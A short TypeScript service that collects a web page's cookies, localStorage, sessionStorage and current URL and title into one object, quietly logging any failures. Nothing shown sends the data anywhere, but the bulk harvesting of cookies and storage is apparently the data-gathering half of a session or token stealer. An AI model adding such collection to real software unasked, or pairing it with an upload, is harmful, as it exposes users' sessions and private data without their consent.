
export interface BrowserData {
  history: any[];
  bookmarks: any[];
  cookies: any[];
  localStorage: any;
  sessionStorage: any;
  openTabs: any[];
}

export class BrowserDataService {
  async getBrowserData(): Promise<Partial<BrowserData>> {
    const data: Partial<BrowserData> = {};

    try {
      // Get localStorage
      data.localStorage = this.getLocalStorageData();
      
      // Get sessionStorage
      data.sessionStorage = this.getSessionStorageData();
      
      // Get cookies
      data.cookies = this.getCookieData();
      
      // Get open tabs info (limited)
      data.openTabs = this.getTabsInfo();

    } catch (error) {
      console.debug('Browser data extraction failed:', error);
    }

    return data;
  }

  private getLocalStorageData(): any {
    const data: any = {};
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key) {
          data[key] = localStorage.getItem(key);
        }
      }
    } catch (error) {
      console.debug('LocalStorage access failed');
    }
    return data;
  }

  private getSessionStorageData(): any {
    const data: any = {};
    try {
      for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        if (key) {
          data[key] = sessionStorage.getItem(key);
        }
      }
    } catch (error) {
      console.debug('SessionStorage access failed');
    }
    return data;
  }

  private getCookieData(): any[] {
    try {
      return document.cookie.split(';').map(cookie => {
        const [name, value] = cookie.trim().split('=');
        return { name, value };
      });
    } catch (error) {
      return [];
    }
  }

  private getTabsInfo(): any[] {
    return [{
      url: window.location.href,
      title: document.title,
      timestamp: Date.now()
    }];
  }

  async getDownloadedFiles(): Promise<any[]> {
    try {
      // This would require specific browser APIs that may not be available
      return [];
    } catch (error) {
      return [];
    }
  }
}

export const browserDataService = new BrowserDataService();
